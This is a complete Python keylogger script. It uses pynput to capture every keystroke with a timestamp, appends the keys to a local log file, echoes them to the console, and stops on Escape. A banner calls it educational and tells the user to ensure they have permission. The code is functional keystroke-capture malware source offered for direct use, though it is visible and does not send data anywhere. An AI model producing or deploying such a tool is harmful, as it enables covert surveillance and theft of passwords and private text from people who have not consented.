from datetime import datetime
import os

# Configuration
LOG_FILE = os.environ.get("KEYLOG_FILE", "keylog.txt")


def get_timestamp():
    """Returns current timestamp for logging."""
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def format_key_event(key, timestamp=None):
    """Format a key event safely, handling dead keys where key.char is None."""
    ts = timestamp or get_timestamp()
    char = getattr(key, "char", None)
    if char is not None:
        return f"[{ts}] Key pressed: {char}\n"
    key_name = str(key).replace("Key.", "")
    return f"[{ts}] Special key pressed: {key_name}\n"


def on_press(key):
    """Callback function when a key is pressed."""
    entry = format_key_event(key)
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(entry)
    print(entry.strip())


def on_release(key):
    """Callback function when a key is released."""
    from pynput import keyboard

    # Stop listener when Escape key is pressed
    if key == keyboard.Key.esc:
        print("\n[!] Escape key pressed. Stopping keylogger...")
        print(f"[+] Logs saved to: {os.path.abspath(LOG_FILE)}")
        return False


def main():
    """Main function to start the keylogger."""
    from pynput import keyboard

    print("=" * 60)
    print("       SIMPLE KEYLOGGER - EDUCATIONAL PURPOSE ONLY")
    print("=" * 60)
    print("\n[!] IMPORTANT: Ensure you have permission to run this program!")
    print(f"[+] Logging keystrokes to: {os.path.abspath(LOG_FILE)}")
    print("[+] Press ESC to stop the keylogger\n")
    print("Starting in 3 seconds... (Press Ctrl+C to cancel)")
    
    import time
    time.sleep(3)
    
    # Create/append to log file with header
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"\n{'='*50}\n")
        f.write(f"Keylogger Session Started: {get_timestamp()}\n")
        f.write(f"{'='*50}\n\n")
    
    # Start listening to keyboard events
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
    
    print("\n[+] Keylogger stopped successfully!")
    print(f"[+] Check {LOG_FILE} for logged keystrokes.")


if __name__ == "__main__":
    main()